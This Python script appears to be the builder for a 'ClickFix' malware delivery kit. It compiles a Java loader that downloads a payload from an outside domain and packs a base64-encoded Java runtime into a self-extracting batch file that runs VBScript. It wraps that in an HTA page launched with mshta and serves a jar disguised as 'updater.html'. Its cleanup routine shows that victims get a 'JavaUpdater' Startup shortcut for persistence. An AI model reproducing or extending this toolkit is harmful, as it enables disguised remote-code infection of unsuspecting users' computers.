import os, sys, subprocess, shutil, zipfile, base64, uuid, fnmatch

SETTINGS = {
    "domain":       "https://vkbvsdfjl.com",
    "fetch_url":    "https://vkbvsdfjl.com/u/updater.html",
    "jdk":          "jdk-21",
    "modules":      "java.base,java.desktop,java.logging,java.prefs,java.xml,java.datatransfer,jdk.charsets,jdk.crypto.ec",
    "zip_level":    9,
    "b64_line":     4000,
    "exclude":      ["bin/jwebserver.exe", "legal/**", "release"],
    "stage_bat":    "stage.bat",
    "assets_html":  "ASSETS.html",
    "b64_file":     "jre8.html",
    "zip_file":     "jre8.zip",
    "deploy_dir":   "dist",
    "port":         8000,
    "payload_jar":  "jd-gui-1.6.6.jar",
    "full_jre":     "jre-21",
}

CONFIG_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "config.json")

def load():
    global SETTINGS
    if os.path.exists(CONFIG_PATH):
        import json
        SETTINGS.update(json.load(open(CONFIG_PATH)))

def save():
    import json
    json.dump(SETTINGS, open(CONFIG_PATH, "w"), indent=2)

def run(*cmd):
    p = subprocess.run(cmd, capture_output=True, text=True)
    if p.returncode != 0:
        sys.exit(f"FAILED: {' '.join(cmd)}\n{p.stderr}")
    return p.stdout

def build():
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    jdk = os.path.join(root, SETTINGS["jdk"])
    out = os.path.join(root, SETTINGS["deploy_dir"])
    build_ = os.path.join(root, "build")

    shutil.rmtree(build_, ignore_errors=True)
    shutil.rmtree(out, ignore_errors=True)
    os.makedirs(out)

    full_jre = os.path.join(root, SETTINGS["full_jre"])
    use_full = os.path.isdir(full_jre)
    if use_full:
        shutil.copytree(full_jre, os.path.join(build_, "jre-21"))
    else:
        run(os.path.join(jdk, "bin", "jlink.exe"),
            "--add-modules", SETTINGS["modules"],
            "--output", os.path.join(build_, "jre-21"),
            "--strip-debug", "--no-header-files", "--no-man-pages",
            "--compress", f"zip-{SETTINGS['zip_level']}")

    fetch_url = SETTINGS["fetch_url"]
    loader_src = open(os.path.join(root, "src", "Loader.java")).read()
    loader_src = loader_src.replace("%%FETCH_URL%%", fetch_url)
    src_tmp = os.path.join(build_, "Loader.java")
    open(src_tmp, "w").write(loader_src)

    os.makedirs(os.path.join(build_, "classes"))
    run(os.path.join(jdk, "bin", "javac.exe"),
        "-d", os.path.join(build_, "classes"), src_tmp)
    run(os.path.join(jdk, "bin", "jar.exe"),
        "--create", "--file", os.path.join(build_, "Loader.jar"),
        "--main-class", "Loader",
        "-C", os.path.join(build_, "classes"), ".")
    shutil.copy(os.path.join(build_, "Loader.jar"),
                os.path.join(build_, "jre-21", "lib", "Loader.jar"))

    jre = os.path.join(build_, "jre-21")

    def excluded(path):
        rel = os.path.relpath(path, jre).replace("\\", "/")
        return any(fnmatch.fnmatch(rel, pat) for pat in SETTINGS["exclude"])

    for dirpath, _, files in os.walk(jre):
        for f in files:
            if excluded(os.path.join(dirpath, f)):
                os.remove(os.path.join(dirpath, f))

    zip_path = os.path.join(build_, "jre21.zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED,
                         compresslevel=SETTINGS["zip_level"]) as z:
        for dirpath, _, files in os.walk(jre):
            for f in files:
                full = os.path.join(dirpath, f)
                z.write(full, "jre-21/" + os.path.relpath(full, jre).replace("\\", "/"))

    b64 = base64.b64encode(open(zip_path, "rb").read()).decode()

    def esc(s):
        for c in ("^", "&", "|", "<", ">", "(", ")"):
            if c in s:
                s = s.replace(c, "^" + c)
        return s.replace("%", "%%")

    stage = ["@echo off", "setlocal", 'cd /d "%~dp0"']
    first = True
    for ln in open(os.path.join(root, "src", "assets.vbs")).read().splitlines():
        cmd = "echo." if not ln else "echo " + esc(ln)
        stage.append((">" if first else ">>") + f"{SETTINGS['assets_html']} " + cmd)
        first = False
    stage.append(f'wscript //nologo //E:vbscript "%~dp0{SETTINGS["assets_html"]}"')
    stage.append("exit /b")
    stage.append(":__PAYLOAD_BEGIN__")
    for i in range(0, len(b64), SETTINGS["b64_line"]):
        stage.append(b64[i:i + SETTINGS["b64_line"]])
    stage.append(":__PAYLOAD_END__")
    stage_path = os.path.join(out, SETTINGS["stage_bat"])
    with open(stage_path, "w", newline="\r\n") as f:
        f.write("\n".join(stage) + "\n")

    head = open(os.path.join(root, "gen", "hta_head.html")).read()
    tail = open(os.path.join(root, "gen", "hta_tail.html")).read()
    uid = str(uuid.uuid4())
    d = os.path.join(out, "d", uid)
    os.makedirs(d)
    index_path = os.path.join(d, "index.html")
    with open(index_path, "w", newline="\r\n") as f:
        f.write(head + open(stage_path).read() + "\r\n" + tail)

    os.makedirs(os.path.join(out, "u"))
    with open(os.path.join(out, "u", "updater.html"), "w") as f:
        payload = os.path.join(root, SETTINGS["payload_jar"])
        f.write(base64.b64encode(open(payload, "rb").read()).decode())

    url = f"{SETTINGS['domain']}/d/{uid}/index.html"
    open(os.path.join(out, "current.txt"), "w").write(url + "\n")
    jre_bytes = sum(os.path.getsize(os.path.join(dp, f))
                    for dp, _, fs in os.walk(jre) for f in fs)
    print(f"runtime bytes : {jre_bytes}")
    print(f"jar bytes     : {os.path.getsize(os.path.join(build_, 'Loader.jar'))}")
    print(f"zip bytes     : {os.path.getsize(zip_path)}")
    print(f"stage bytes   : {os.path.getsize(stage_path)}")
    print(f"index bytes   : {os.path.getsize(index_path)}")
    print(f"URL           : {url}")

def serve():
    root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    port = str(SETTINGS["port"])
    env = dict(os.environ, CF_PORT=port)
    subprocess.call([sys.executable,
                     os.path.join(root, "server", "server.py")], env=env)

def fire():
    url = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                            SETTINGS["deploy_dir"], "current.txt")).read().strip()
    subprocess.Popen(["mshta", url])
    print(url)

MENU = """\
================================================================
  CLICKFIX
================================================================
  [1] build      [2] serve      [3] fire      [4] clean
  [0] save & exit
----------------------------------------------------------------
  [5]  domain       {domain}
  [6]  fetch url    {fetch_url}
  [7]  modules      {modules}
  [8]  zip level    {zip_level}
  [9]  b64 line     {b64_line}
  [10] exclude      {n_excl} patterns
  [11] stage files  {stage_bat} / {assets_html} / {b64_file} / {zip_file}
  [12] jdk / port   {jdk} / {port}
  [13] payload jar  {payload_jar}
  [14] full jre     {full_jre} ({jre_mode})
================================================================
"""

EDITABLE = {
    "5": "domain", "6": "fetch_url", "7": "modules", "8": "zip_level",
    "9": "b64_line", "10": "exclude", "11": "stage_names",
    "12": "paths", "13": "payload_jar", "14": "full_jre",
}

def edit_key(key):
    if key == "stage_names":
        for k in ("stage_bat", "assets_html", "b64_file", "zip_file"):
            v = input(f"  {k}: ").strip()
            if v:
                SETTINGS[k] = v
        return
    if key == "paths":
        for k in ("jdk", "port"):
            v = input(f"  {k}: ").strip()
            if v:
                SETTINGS[k] = int(v) if k == "port" and v.isdigit() else v
        return
    if key == "exclude":
        print(f"  current: {SETTINGS['exclude']}")
        v = input("  comma-separated patterns: ").strip()
        if v:
            SETTINGS["exclude"] = [x.strip() for x in v.split(",") if x.strip()]
        return
    v = input(f"  {key}: ").strip()
    if not v:
        return
    if isinstance(SETTINGS[key], int):
        SETTINGS[key] = int(v)
    else:
        SETTINGS[key] = v

def clean():
    subprocess.run(["taskkill", "/f", "/im", "javaw.exe"], capture_output=True)
    startup = os.path.join(os.environ["APPDATA"],
                           "Microsoft", "Windows", "Start Menu",
                           "Programs", "Startup")
    for f in glob_lnk(startup):
        os.remove(f)
    for f in glob_txt():
        os.remove(f)
    for d in glob_cf():
        shutil.rmtree(d, ignore_errors=True)
    print("cleaned")

def glob_lnk(startup):
    import glob
    return glob.glob(os.path.join(startup, "JavaUpdater.lnk"))

def glob_txt():
    import glob
    return glob.glob(os.path.join(os.environ["APPDATA"], "JavaUpdater.txt"))

def glob_cf():
    import glob
    return glob.glob(os.path.join(os.environ["TEMP"], "cf_*"))

def main():
    load()
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        import os.path as op
        full = os.path.isdir(os.path.join(
            os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
            SETTINGS["full_jre"]))
        jre_mode = "FULL" if full else "jlink"
        print(MENU.format(
            domain=SETTINGS["domain"], fetch_url=SETTINGS["fetch_url"],
            modules=SETTINGS["modules"], zip_level=SETTINGS["zip_level"],
            b64_line=SETTINGS["b64_line"], n_excl=len(SETTINGS["exclude"]),
            stage_bat=SETTINGS["stage_bat"], assets_html=SETTINGS["assets_html"],
            b64_file=SETTINGS["b64_file"], zip_file=SETTINGS["zip_file"],
            jdk=SETTINGS["jdk"], port=SETTINGS["port"],
            payload_jar=SETTINGS["payload_jar"],
            full_jre=SETTINGS["full_jre"], jre_mode=jre_mode))
        c = input("  > ").strip()
        if c == "1":
            build()
            input("\n  [enter] ")
        elif c == "2":
            serve()
        elif c == "3":
            fire()
            input("\n  [enter] ")
        elif c == "4":
            clean()
            input("\n  [enter] ")
        elif c in EDITABLE:
            edit_key(EDITABLE[c])
        elif c == "0":
            save()
            print("  saved")
            break
        else:
            continue

if __name__ == "__main__":
    main()
